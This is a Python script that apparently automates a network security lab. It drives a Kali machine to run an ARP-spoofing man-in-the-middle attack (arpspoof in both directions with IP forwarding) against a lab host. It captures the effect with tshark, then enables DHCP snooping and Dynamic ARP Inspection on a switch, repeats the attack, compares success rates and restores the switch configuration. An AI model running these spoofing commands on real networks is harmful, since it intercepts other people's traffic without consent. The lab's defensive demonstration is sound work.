import sys, time, re, subprocess, shutil, os; sys.path.insert(0, '.')
from sw import *
from lab import start_capture, stop_capture, TSHARK
import kali

CAP = 'ataques/arp_spoofing/capturas/'
s = SW(); pc1 = VP('PC1')
EDIT = r"C:\Program Files\Wireshark\editcap.exe"
KALI_MAC = '00:50:56:00:10:66'


def pcap_to_repo(src, rel):
    dst = os.path.join(REPO, rel)
    subprocess.run([EDIT, '-F', 'pcapng', src, dst], check=True)
    return dst


def icmp_table(pcap):
    out = subprocess.run([TSHARK, '-r', pcap, '-Y', 'icmp', '-T', 'fields', '-E', 'header=y',
                          '-e', 'frame.number', '-e', 'eth.src', '-e', 'eth.dst', '-e', 'ip.src',
                          '-e', 'ip.dst', '-e', 'icmp.type', '-e', 'icmp.seq'], capture_output=True, text=True)
    return out.stdout


def pc1_gw_mac():
    pc1.run('ping 10.0.10.1 -c 1')
    a = pc1.run('show arp')
    m = re.search(r'([0-9a-f:]{17})\s+10\.0\.10\.1\b', a)
    return (m.group(1) if m else None), a


def start_spoof():
    kali.run('echo 1 > /proc/sys/net/ipv4/ip_forward; sysctl -w net.ipv4.conf.all.send_redirects=0 net.ipv4.conf.eth0.send_redirects=0')
    kali.background('arpspoof -i eth0 -t 10.0.10.11 10.0.10.1', '/tmp/arpspoof_A.log')
    kali.background('arpspoof -i eth0 -t 10.0.10.1 10.0.10.11', '/tmp/arpspoof_B.log')


def stop_spoof():
    kali.run('killall -INT arpspoof; sleep 6; killall -q arpspoof; true')


log = []
def note(t):
    print(t); log.append(t)

# ---------- Step 1: baseline ----------
gw_mac, arp0 = pc1_gw_mac()
B = block('PC1> show ip', pc1.run('show ip'))
B += block('PC1> show arp (before)', arp0)
B += block('SW1# show ip arp 10.0.10.11 (before)', s.show('show ip arp 10.0.10.11'))
B += block('SW1# show interfaces Vlan10 | include bia (gateway MAC)', s.show('show interfaces Vlan10 | include bia'))
B += block('kali$ ip link show eth0', kali.run('ip link show eth0', sudo=False))
save_text(CAP + '01_baseline_arp.txt', B)
note(f'baseline gw_mac on PC1 = {gw_mac}')

# ---------- Step 2-3: attack + effect (attempt 1 with full capture) ----------
start_spoof(); time.sleep(12)
start_capture('SW1', 'KALI', 'arp_mitm.pcap'); time.sleep(2)
ping = pc1.run('ping 10.0.20.11 -c 5', timeout=120)
mac1, arp1 = pc1_gw_mac()
swarp1 = s.show('show ip arp 10.0.10.11')
time.sleep(2); p = stop_capture('SW1', 'KALI')
E = block('kali: arpspoof (first lines, terminal A)', kali.run('head -5 /tmp/arpspoof_A.log'))
E += block('kali: arpspoof (first lines, terminal B)', kali.run('head -5 /tmp/arpspoof_B.log'))
E += block('PC1> ping 10.0.20.11 -c 5 (during the MITM)', ping)
E += block('PC1> show arp (during the attack)', arp1)
E += block('SW1# show ip arp 10.0.10.11 (during the attack)', swarp1)
save_text(CAP + '03_poisoned_tables.txt', E)
pcap_to_repo(p, 'evidencia/arp_mitm.pcapng')
save_text(CAP + '02_mitm_icmp_tshark.txt', block('tshark -Y icmp (enlace SW1 Gi0/1 <-> KALI)', icmp_table(p)))
note(f'attempt 1 no defense: gw_mac on PC1 = {mac1} ({"KALI" if mac1 == KALI_MAC else "real"})')
stop_spoof(); pc1.run('clear arp'); s.show('clear arp-cache')

# ---------- attempts 2 and 3 no defense (metric) ----------
res_sin = [mac1 == KALI_MAC]
for i in (2, 3):
    start_spoof(); time.sleep(12)
    m, _ = pc1_gw_mac(); res_sin.append(m == KALI_MAC)
    note(f'attempt {i} no defense: gw_mac on PC1 = {m}')
    stop_spoof(); pc1.run('clear arp'); s.show('clear arp-cache'); time.sleep(3)

# ---------- Step 4: defense ----------
start_spoof(); time.sleep(8)  # the attack stays active while defending
errs = s.config(['ip dhcp snooping', 'ip dhcp snooping vlan 10', 'no ip dhcp snooping information option',
                 'ip arp inspection vlan 10'])
D = block('Configuration applied (errors)', str(errs or 'none'))
D += block('PC1> clear ip', pc1.run('clear ip'))
D += block('PC1> ip dhcp', pc1.run('ip dhcp', timeout=120))
D += block('SW1# clear arp-cache', s.show('clear arp-cache'))
time.sleep(3)
D += block('SW1# show ip dhcp snooping binding', s.show('show ip dhcp snooping binding'))
D += block('SW1# show ip arp inspection vlan 10', s.show('show ip arp inspection vlan 10'))
D += block('SW1# show ip arp inspection statistics vlan 10 (start)', s.show('show ip arp inspection statistics vlan 10'))
save_text(CAP + '04_defense_config.txt', D)

# ---------- Step 5: repeat the same test ----------
time.sleep(10)
pc1.run('clear arp')
start_capture('SW1', 'KALI', 'arp_post_defense.pcap'); time.sleep(2)
ping2 = pc1.run('ping 10.0.20.11 -c 5', timeout=120)
mac2, arp2 = pc1_gw_mac()
time.sleep(2); p2 = stop_capture('SW1', 'KALI')
P5 = block('PC1> ping 10.0.20.11 -c 5 (with DAI)', ping2)
P5 += block('PC1> show arp (with DAI)', arp2)
P5 += block('SW1# show ip arp 10.0.10.11 (with DAI)', s.show('show ip arp 10.0.10.11'))
P5 += block('tshark -Y icmp on Kali link (with DAI): PC1 ICMP passing through Kali', icmp_table(p2) or '(none)')
P5 += block('kali$ ping -c3 10.0.10.1 (side effect: Kali with static IP)', kali.run('ping -c3 -W2 10.0.10.1'))
save_text(CAP + '06_post_defense.txt', P5)
pcap_to_repo(p2, 'evidencia/arp_post_defense.pcapng')
note(f'attempt 1 with defense: gw_mac on PC1 = {mac2}')
res_con = [mac2 == KALI_MAC]
for i in (2, 3):
    pc1.run('clear arp'); time.sleep(12)
    m, _ = pc1_gw_mac(); res_con.append(m == KALI_MAC)
    note(f'attempt {i} with defense: gw_mac on PC1 = {m}')
S = block('SW1# show ip arp inspection statistics vlan 10 (after 3 attempts with defense)', s.show('show ip arp inspection statistics vlan 10'))
S += block('SW1# show logging | include DAI (latest)', '\n'.join(s.show('show logging | include DAI').splitlines()[-12:]))
save_text(CAP + '05_dai_stats_drop.txt', S)

# ---------- Step 6: restore ----------
stop_spoof()
kali.run('echo 0 > /proc/sys/net/ipv4/ip_forward')
s.c.s.sendall(b'configure replace nvram:startup-config force\r'); rr = clean(s.c.until(r'SW1#\s*$', timeout=180))
s.show('clear arp-cache'); pc1.run('clear arp')
R = block('configure replace nvram:startup-config force', rr)
R += block('show running-config | include snooping|inspection (must be empty)', s.show('show running-config | include snooping|inspection'))
R += block('PC1> ping 10.0.20.11 -c 5 (baseline restored)', pc1.run('ping 10.0.20.11 -c 5', timeout=120))
R += block('kali$ ping -c3 10.0.10.1 (baseline restored)', kali.run('ping -c3 -W2 10.0.10.1'))
save_text(CAP + '07_restore.txt', R)
note(f'METRICS no defense successful={sum(res_sin)}/3 ; with defense successful={sum(res_con)}/3')
save_text(CAP + '00_run_summary.txt', '\n'.join(log))
